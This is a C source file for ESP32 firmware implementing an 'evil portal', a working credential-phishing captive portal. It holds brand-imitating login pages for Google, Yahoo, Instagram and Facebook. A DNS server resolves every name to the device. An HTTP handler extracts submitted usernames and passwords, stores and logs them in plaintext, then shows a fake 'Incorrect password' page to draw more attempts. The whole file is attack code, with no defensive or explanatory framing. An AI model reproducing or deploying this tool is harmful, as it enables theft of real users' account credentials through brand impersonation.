#include "evil_portal.h"
#include "lwip/sockets.h"
#include "lwip/inet.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/portmacro.h"
#include "esp_log.h"
#include <string.h>
#include <stdlib.h>
#include <ctype.h>
#include <stdio.h>

static const char *TAG = "portal";

static const char s_login_page[] =
    "<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>WiFi Login</title><style>"
    "body{font-family:sans-serif;background:#eef2f7;margin:0;padding:24px}"
    ".card{max-width:380px;margin:40px auto;background:#fff;border-radius:12px;padding:24px;"
    "box-shadow:0 4px 18px rgba(0,0,0,.15)}h2{margin:0 0 12px;color:#1f2937}"
    "p{color:#475569}input{width:100%;padding:12px;margin:8px 0;border:1px solid #cbd5e1;"
    "border-radius:8px;box-sizing:border-box;font-size:15px}"
    "button{width:100%;padding:12px;background:#2563eb;color:#fff;border:0;border-radius:8px;"
    "font-size:16px;margin-top:8px}"
    "</style></head><body><div class=card><h2>WiFi Login</h2>"
    "<p>Sign in to continue browsing.</p>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Username or email' autocomplete=off>"
    "<input name=pass type=password placeholder='Password'>"
    "<button type=submit>Connect</button></form></div></body></html>";

static const char s_google_page[] =
    "<!doctype html><html><head><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Sign in - Google Accounts</title><style>"
    "body{font-family:Arial,Roboto,sans-serif;background:#fff;color:#202124;margin:0;"
    "display:flex;justify-content:center;align-items:center;min-height:100vh}"
    ".card{width:380px;max-width:94vw;border:1px solid #dadce0;border-radius:8px;"
    "padding:38px 32px;text-align:center;box-sizing:border-box}"
    ".logo{font-size:38px;font-weight:700;letter-spacing:-2px;margin-bottom:8px}"
    ".logo span:nth-child(1){color:#4285f4}.logo span:nth-child(2){color:#ea4335}"
    ".logo span:nth-child(3){color:#fbbc05}.logo span:nth-child(4){color:#4285f4}"
    ".logo span:nth-child(5){color:#34a853}.logo span:nth-child(6){color:#ea4335}"
    "h1{font-weight:400;font-size:24px;margin:8px 0 4px}"
    "p.sub{color:#5f6368;font-size:15px;margin:0 0 24px}"
    "input{width:100%;padding:13px 14px;margin:6px 0;border:1px solid #dadce0;"
    "border-radius:4px;font-size:15px;box-sizing:border-box}"
    "input:focus{outline:2px solid #1a73e8;border-color:transparent}"
    "button{width:100%;padding:11px;margin-top:18px;background:#1a73e8;color:#fff;border:0;"
    "border-radius:4px;font-size:15px;font-weight:500;cursor:pointer}"
    ".row{display:flex;justify-content:space-between;font-size:13px;margin-top:18px}"
    ".row a{color:#1a73e8;text-decoration:none}"
    "</style></head><body><div class=card>"
    "<div class=logo><span>G</span><span>o</span><span>o</span><span>g</span><span>l</span><span>e</span></div>"
    "<h1>Sign in</h1><p class=sub>Use your Google Account</p>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Email or phone' autocomplete=username required>"
    "<input name=pass type=password placeholder='Enter your password' autocomplete=current-password required>"
    "<button type=submit>Next</button></form>"
    "<div class=row><a href='#'>Forgot email?</a><a href='#'>Create account</a></div>"
    "</div></body></html>";

static const char s_yahoo_page[] =
    "<!doctype html><html><head><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Sign in to Yahoo</title><style>"
    "body{font-family:Arial,Helvetica,sans-serif;background:#f5f6fa;color:#232a31;margin:0;"
    "display:flex;justify-content:center;align-items:center;min-height:100vh}"
    ".card{width:360px;max-width:94vw;background:#fff;border-radius:8px;padding:34px 30px;"
    "box-shadow:0 2px 16px rgba(0,0,0,.12);box-sizing:border-box;text-align:center}"
    ".logo{font-size:40px;font-weight:800;letter-spacing:-2px;color:#6001d2;margin-bottom:8px}"
    ".logo span{color:#ff0051}"
    "h1{font-size:22px;font-weight:600;margin:6px 0 22px}"
    "input{width:100%;padding:13px 12px;margin:7px 0;border:1px solid #b9c1c9;"
    "border-radius:5px;font-size:15px;box-sizing:border-box}"
    "button{width:100%;padding:12px;margin-top:16px;background:#6001d2;color:#fff;border:0;"
    "border-radius:24px;font-size:16px;font-weight:700;cursor:pointer}"
    ".links{font-size:13px;margin-top:18px}.links a{color:#6001d2;text-decoration:none;display:block;margin:7px 0}"
    "</style></head><body><div class=card>"
    "<div class=logo>yahoo<span>!</span></div><h1>Sign in to Yahoo</h1>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Username, email or mobile' autocomplete=username required>"
    "<input name=pass type=password placeholder='Password' autocomplete=current-password required>"
    "<button type=submit>Next</button></form>"
    "<div class=links><a href='#'>Forgot username?</a><a href='#'>Create an account</a></div>"
    "</div></body></html>";

static const char s_instagram_page[] =
    "<!doctype html><html><head><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Instagram</title><style>"
    "body{font-family:Arial,Helvetica,sans-serif;background:#fafafa;color:#262626;margin:0;"
    "min-height:100vh;display:flex;align-items:center;justify-content:center}"
    ".wrap{width:350px;max-width:94vw}"
    ".card{background:#fff;border:1px solid #dbdbdb;border-radius:4px;padding:34px 34px 22px;"
    "text-align:center;box-sizing:border-box}"
    ".logo{font-family:'Brush Script MT','Segoe Script',cursive;font-size:42px;font-weight:700;"
    "background:linear-gradient(45deg,#f09433,#e6683c,#dc2743,#cc2366,#bc1888);"
    "-webkit-background-clip:text;background-clip:text;color:transparent;margin-bottom:16px}"
    "input{width:100%;padding:11px 10px;margin:5px 0;border:1px solid #dbdbdb;"
    "border-radius:4px;background:#fafafa;font-size:13px;box-sizing:border-box}"
    "button{width:100%;padding:9px;margin-top:12px;background:#0095f6;color:#fff;border:0;"
    "border-radius:8px;font-size:14px;font-weight:700;cursor:pointer}"
    ".or{display:flex;align-items:center;color:#8e8e8e;font-size:12px;margin:18px 0 12px}"
    ".or:before,.or:after{content:'';flex:1;height:1px;background:#dbdbdb;margin:0 16px}"
    ".fb{color:#385185;font-size:14px;font-weight:700;text-decoration:none;display:block}"
    ".forgot{color:#00376b;font-size:12px;text-decoration:none;display:block;margin-top:18px}"
    ".signup{background:#fff;border:1px solid #dbdbdb;border-radius:4px;margin-top:12px;"
    "padding:20px;text-align:center;font-size:14px}"
    ".signup a{color:#0095f6;font-weight:700;text-decoration:none}"
    "</style></head><body><div class=wrap><div class=card>"
    "<div class=logo>Instagram</div>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Phone number, username, or email' autocomplete=username required>"
    "<input name=pass type=password placeholder='Password' autocomplete=current-password required>"
    "<button type=submit>Log in</button></form>"
    "<div class=or>OR</div><a class=fb href='#'>Log in with Facebook</a>"
    "<a class=forgot href='#'>Forgot password?</a></div>"
    "<div class=signup>Don't have an account? <a href='#'>Sign up</a></div>"
    "</div></body></html>";

static const char s_facebook_page[] =
    "<!doctype html><html><head><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Log into Facebook</title><style>"
    "body{font-family:Helvetica,Arial,sans-serif;background:#f0f2f5;color:#1c1e21;margin:0;"
    "min-height:100vh}"
    ".top{background:#fff;border-bottom:1px solid #dddfe2;padding:16px 0;text-align:center}"
    ".top .logo{color:#1877f2;font-size:34px;font-weight:800;letter-spacing:-1px;"
    "font-family:Helvetica,Arial,sans-serif}"
    ".wrap{display:flex;justify-content:center;padding:34px 16px}"
    ".card{width:396px;max-width:100%;background:#fff;border-radius:8px;padding:28px 28px 24px;"
    "box-shadow:0 2px 4px rgba(0,0,0,.1),0 8px 16px rgba(0,0,0,.1);box-sizing:border-box;text-align:center}"
    "h1{font-size:22px;font-weight:700;margin:0 0 14px}"
    "input{width:100%;padding:13px 14px;margin:6px 0;border:1px solid #dddfe2;"
    "border-radius:6px;font-size:15px;box-sizing:border-box}"
    "input:focus{outline:2px solid #1877f2;border-color:transparent}"
    ".login{width:100%;padding:12px;margin-top:8px;background:#1877f2;color:#fff;border:0;"
    "border-radius:6px;font-size:17px;font-weight:700;cursor:pointer}"
    ".forgot{display:block;color:#1877f2;font-size:14px;text-decoration:none;margin:14px 0 18px}"
    ".line{height:1px;background:#dadde1;margin:0 0 18px}"
    ".new{display:inline-block;padding:12px 26px;background:#42b72a;color:#fff;"
    "border-radius:6px;font-size:16px;font-weight:700;text-decoration:none}"
    "</style></head><body>"
    "<div class=top><div class=logo>facebook</div></div>"
    "<div class=wrap><div class=card><h1>Log into Facebook</h1>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Email or mobile number' autocomplete=username required>"
    "<input name=pass type=password placeholder='Password' autocomplete=current-password required>"
    "<button class=login type=submit>Log In</button></form>"
    "<a class=forgot href='#'>Forgot password?</a><div class=line></div>"
    "<a class=new href='#'>Create new account</a></div></div></body></html>";

static const char s_fail_page[] =
    "<!doctype html><html><head><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Incorrect password</title><style>"
    "body{font-family:Arial,sans-serif;background:#f5f6fa;color:#202124;margin:0;"
    "display:flex;justify-content:center;align-items:center;min-height:100vh}"
    ".card{width:360px;max-width:94vw;background:#fff;border-radius:10px;padding:30px;"
    "box-shadow:0 4px 18px rgba(0,0,0,.12);box-sizing:border-box;text-align:center}"
    "h1{font-size:22px;margin:0 0 8px;color:#c5221f}p{color:#5f6368;margin:0 0 20px}"
    "input{width:100%;padding:12px;margin:6px 0;border:1px solid #cbd5e1;"
    "border-radius:6px;font-size:15px;box-sizing:border-box}"
    "button{width:100%;padding:11px;margin-top:12px;background:#1a73e8;color:#fff;border:0;"
    "border-radius:6px;font-size:15px;font-weight:600;cursor:pointer}"
    "</style></head><body><div class=card>"
    "<h1>Incorrect password</h1><p>The password you entered is incorrect. Please try again.</p>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Email or phone' autocomplete=off>"
    "<input name=pass type=password placeholder='Password'>"
    "<button type=submit>Try again</button></form></div></body></html>";

static volatile bool s_running;
static volatile bool s_dns_up;
static volatile bool s_http_up;
static volatile int s_site = PORTAL_SITE_GENERIC;
static TaskHandle_t s_dns_task;
static TaskHandle_t s_http_task;
static portMUX_TYPE s_mux = portMUX_INITIALIZER_UNLOCKED;
static char s_user[33];
static char s_pass[33];
static volatile int s_cred_count;

static const char *login_page_for(int site)
{
    switch (site) {
    case PORTAL_SITE_GOOGLE:
        return s_google_page;
    case PORTAL_SITE_YAHOO:
        return s_yahoo_page;
    case PORTAL_SITE_INSTAGRAM:
        return s_instagram_page;
    case PORTAL_SITE_FACEBOOK:
        return s_facebook_page;
    default:
        return s_login_page;
    }
}

void portal_set_site(int site)
{
    if (site < 0 || site >= PORTAL_SITE_COUNT) {
        site = PORTAL_SITE_GENERIC;
    }
    s_site = site;
}

const char *portal_site_name(int site)
{
    switch (site) {
    case PORTAL_SITE_GOOGLE:
        return "Google";
    case PORTAL_SITE_YAHOO:
        return "Yahoo";
    case PORTAL_SITE_INSTAGRAM:
        return "Instagram";
    case PORTAL_SITE_FACEBOOK:
        return "Facebook";
    default:
        return "WiFi";
    }
}

static void store_cred(const char *user, const char *pass)
{
    portENTER_CRITICAL(&s_mux);
    strncpy(s_user, user, sizeof(s_user) - 1);
    s_user[sizeof(s_user) - 1] = '\0';
    strncpy(s_pass, pass, sizeof(s_pass) - 1);
    s_pass[sizeof(s_pass) - 1] = '\0';
    s_cred_count++;
    portEXIT_CRITICAL(&s_mux);
    ESP_LOGI(TAG, "captured credentials user='%s' pass='%s'", user, pass);
}

int portal_cred_count(void)
{
    return s_cred_count;
}

void portal_get_last_cred(char *user, size_t user_len, char *pass, size_t pass_len)
{
    if (!user || !pass || user_len == 0 || pass_len == 0) {
        return;
    }
    portENTER_CRITICAL(&s_mux);
    strncpy(user, s_user, user_len - 1);
    user[user_len - 1] = '\0';
    strncpy(pass, s_pass, pass_len - 1);
    pass[pass_len - 1] = '\0';
    portEXIT_CRITICAL(&s_mux);
}

void portal_get_status(bool *dns_up, bool *http_up)
{
    if (dns_up) {
        *dns_up = s_dns_up;
    }
    if (http_up) {
        *http_up = s_http_up;
    }
}

static void dns_task(void *arg)
{
    (void)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_IP);
    if (sock < 0) {
        ESP_LOGE(TAG, "dns socket failed");
        s_dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    int opt = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(53);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "dns bind failed");
        close(sock);
        s_dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    s_dns_up = true;
    ESP_LOGI(TAG, "DNS server up");

    uint8_t buf[512];
    uint8_t out[512];
    while (s_running) {
        struct sockaddr_in src;
        socklen_t slen = sizeof(src);
        int len = recvfrom(sock, buf, sizeof(buf), 0, (struct sockaddr *)&src, &slen);
        if (len < 12) {
            continue;
        }

        int pos = 12;
        while (pos < len) {
            uint8_t b = buf[pos];
            if (b == 0) {
                pos++;
                break;
            }
            if ((b & 0xC0) == 0xC0) {
                pos += 2;
                break;
            }
            pos += 1 + b;
        }
        if (pos + 4 > len) {
            continue;
        }
        pos += 4;

        if (pos + 16 > (int)sizeof(out)) {
            continue;
        }
        memcpy(out, buf, (size_t)pos);
        out[2] = 0x81;
        out[3] = 0x80;
        out[6] = 0x00;
        out[7] = 0x01;
        out[8] = 0x00;
        out[9] = 0x00;
        out[10] = 0x00;
        out[11] = 0x00;

        static const uint8_t ans[] = {
            0xC0, 0x0C,
            0x00, 0x01,
            0x00, 0x01,
            0x00, 0x00, 0x00, 0x3C,
            0x00, 0x04,
            192, 168, 4, 1,
        };
        memcpy(out + pos, ans, sizeof(ans));
        int rlen = pos + (int)sizeof(ans);
        sendto(sock, out, rlen, 0, (struct sockaddr *)&src, slen);
    }

    s_dns_up = false;
    close(sock);
    ESP_LOGI(TAG, "DNS server stopped");
    s_dns_task = NULL;
    vTaskDelete(NULL);
}

static int send_all(int fd, const char *buf, int len)
{
    int sent = 0;
    while (sent < len) {
        int r = send(fd, buf + sent, len - sent, 0);
        if (r <= 0) {
            return -1;
        }
        sent += r;
    }
    return 0;
}

static void send_page(int fd, const char *page)
{
    char hdr[160];
    int plen = (int)strlen(page);
    int n = snprintf(hdr, sizeof(hdr),
                     "HTTP/1.1 200 OK\r\n"
                     "Content-Type: text/html; charset=utf-8\r\n"
                     "Content-Length: %d\r\n"
                     "Connection: close\r\n\r\n", plen);
    if (n > 0) {
        send_all(fd, hdr, n);
        send_all(fd, page, plen);
    }
}

static int ci_prefix(const char *s, const char *p)
{
    while (*p) {
        char a = *s++;
        char b = *p++;
        if (a >= 'A' && a <= 'Z') {
            a = (char)(a + 32);
        }
        if (b >= 'A' && b <= 'Z') {
            b = (char)(b + 32);
        }
        if (a != b) {
            return 0;
        }
    }
    return 1;
}

static int find_content_length(const char *req, const char *hdr_end)
{
    for (const char *p = req; p + 15 <= hdr_end; p++) {
        if (ci_prefix(p, "content-length:")) {
            return atoi(p + 15);
        }
    }
    return 0;
}

static void url_decode(const char *src, int srclen, char *dst, size_t dstlen)
{
    size_t j = 0;
    for (int i = 0; i < srclen && j + 1 < dstlen; i++) {
        char c = src[i];
        if (c == '+') {
            c = ' ';
        } else if (c == '%' && i + 2 < srclen &&
                   isxdigit((unsigned char)src[i + 1]) &&
                   isxdigit((unsigned char)src[i + 2])) {
            char hex[3] = { src[i + 1], src[i + 2], 0 };
            c = (char)strtol(hex, NULL, 16);
            i += 2;
        }
        dst[j++] = c;
    }
    dst[j] = '\0';
}

static int extract_field(const char *body, const char *key, char *out, size_t outlen)
{
    char pat[16];
    snprintf(pat, sizeof(pat), "%s=", key);
    const char *p = body;
    while ((p = strstr(p, pat)) != NULL) {
        if (p == body || p[-1] == '&') {
            p += strlen(pat);
            const char *end = p;
            while (*end && *end != '&' && *end != ' ' && *end != '\r' && *end != '\n') {
                end++;
            }
            url_decode(p, (int)(end - p), out, outlen);
            return 1;
        }
        p++;
    }
    return 0;
}

static void handle_client(int fd)
{
    struct timeval tv = { .tv_sec = 1, .tv_usec = 0 };
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    char req[1800];
    int total = 0;
    int need = 0;
    char *hdr_end = NULL;

    while (total < (int)sizeof(req) - 1) {
        int r = recv(fd, req + total, sizeof(req) - 1 - (size_t)total, 0);
        if (r <= 0) {
            break;
        }
        total += r;
        req[total] = '\0';

        if (!hdr_end) {
            hdr_end = strstr(req, "\r\n\r\n");
            if (hdr_end) {
                need = find_content_length(req, hdr_end);
            }
        }
        if (hdr_end) {
            int have = total - (int)((hdr_end + 4) - req);
            if (have >= need) {
                break;
            }
        }
    }

    if (!hdr_end) {
        return;
    }

    const char *body = hdr_end + 4;
    if (strncmp(req, "POST ", 5) == 0) {
        char user[33] = {0};
        char pass[33] = {0};
        int got_u = extract_field(body, "user", user, sizeof(user));
        int got_p = extract_field(body, "pass", pass, sizeof(pass));
        if (got_u || got_p) {
            store_cred(user, pass);
        }
        send_page(fd, s_fail_page);
    } else {
        send_page(fd, login_page_for(s_site));
    }
}

static void http_task(void *arg)
{
    (void)arg;
    int srv = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
    if (srv < 0) {
        ESP_LOGE(TAG, "http socket failed");
        s_http_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    int opt = 1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(80);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(srv, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "http bind failed");
        close(srv);
        s_http_task = NULL;
        vTaskDelete(NULL);
        return;
    }
    if (listen(srv, 4) < 0) {
        ESP_LOGE(TAG, "http listen failed");
        close(srv);
        s_http_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    s_http_up = true;
    ESP_LOGI(TAG, "HTTP server up");

    while (s_running) {
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(srv, &rfds);
        struct timeval tv = { .tv_sec = 0, .tv_usec = 200000 };
        int sel = select(srv + 1, &rfds, NULL, NULL, &tv);
        if (sel <= 0) {
            continue;
        }

        struct sockaddr_in cli;
        socklen_t clen = sizeof(cli);
        int c = accept(srv, (struct sockaddr *)&cli, &clen);
        if (c < 0) {
            continue;
        }
        handle_client(c);
        close(c);
    }

    s_http_up = false;
    close(srv);
    ESP_LOGI(TAG, "HTTP server stopped");
    s_http_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t portal_start(void)
{
    if (s_running) {
        return ESP_OK;
    }
    s_running = true;
    s_dns_up = false;
    s_http_up = false;

    if (xTaskCreate(dns_task, "portal_dns", 4096, NULL, 5, &s_dns_task) != pdPASS) {
        s_running = false;
        return ESP_ERR_NO_MEM;
    }
    if (xTaskCreate(http_task, "portal_http", 6144, NULL, 5, &s_http_task) != pdPASS) {
        s_running = false;
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

void portal_stop(void)
{
    if (!s_running && !s_dns_task && !s_http_task) {
        return;
    }
    s_running = false;
    for (int i = 0; i < 200; i++) {
        if (!s_dns_task && !s_http_task) {
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    s_dns_up = false;
    s_http_up = false;
}

void portal_reset(void)
{
    portENTER_CRITICAL(&s_mux);
    s_cred_count = 0;
    s_user[0] = '\0';
    s_pass[0] = '\0';
    portEXIT_CRITICAL(&s_mux);
}
